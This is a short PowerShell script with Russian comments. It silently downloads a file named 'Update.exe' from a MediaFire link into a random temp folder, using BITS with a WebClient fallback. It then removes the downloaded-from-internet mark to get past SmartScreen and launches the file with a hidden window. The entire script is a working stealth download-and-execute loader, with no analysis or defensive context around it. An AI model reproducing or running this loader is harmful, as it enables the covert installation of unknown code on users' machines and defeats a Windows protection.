`# Скрываем окно консоли (если запущено через powershell.exe, а не pwsh)
# Для полного скрытия лучше запускать через wscript / -WindowStyle Hidden

$ErrorActionPreference = 'SilentlyContinue'

$url       = 'https://download944.mediafire.com/7fjjyhsf85jgpOs8xbbAs6xB1NGBDPxgZzQubOCDHdHiU8DGHY3mMi4XzUYHzqp4fNHE24oFSiKYMBmi8AZaR-lNa-jbItra17HMOEz_In1KZeDv0RiOfSIF_kwQQ8cf-ShYzMnaoEDKeU1oL-Cj12CDftSTaOI5fShaeJ2W-0wNwjDE/0flysfgz4vkex4e/Update.exe'
$tempDir   = Join-Path $env:TEMP ('upd_' + [guid]::NewGuid().ToString('N'))
$destFile  = Join-Path $tempDir 'Update.exe'

# 1. Создаём временную папку
New-Item -ItemType Directory -Path $tempDir -Force | Out-Null

# 2. Фоновое скачивание через BITS (не блокирует, работает в фоне, устойчиво к обрывам)
try {
    Start-BitsTransfer -Source $url -Destination $destFile -Priority Low
}
catch {
    # Fallback — WebClient, если BITS недоступен
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add('User-Agent','Mozilla/5.0')
    $wc.DownloadFile($url, $destFile)
    $wc.Dispose()
}

# 3. Проверка и запуск
if (Test-Path $destFile) {
    # Снимаем метку "скачано из интернета" (иначе SmartScreen/Zone.Identifier)
    Unblock-File -Path $destFile -ErrorAction SilentlyContinue

    # Запуск без окна
    Start-Process -FilePath $destFile -WindowStyle Hidden
}`
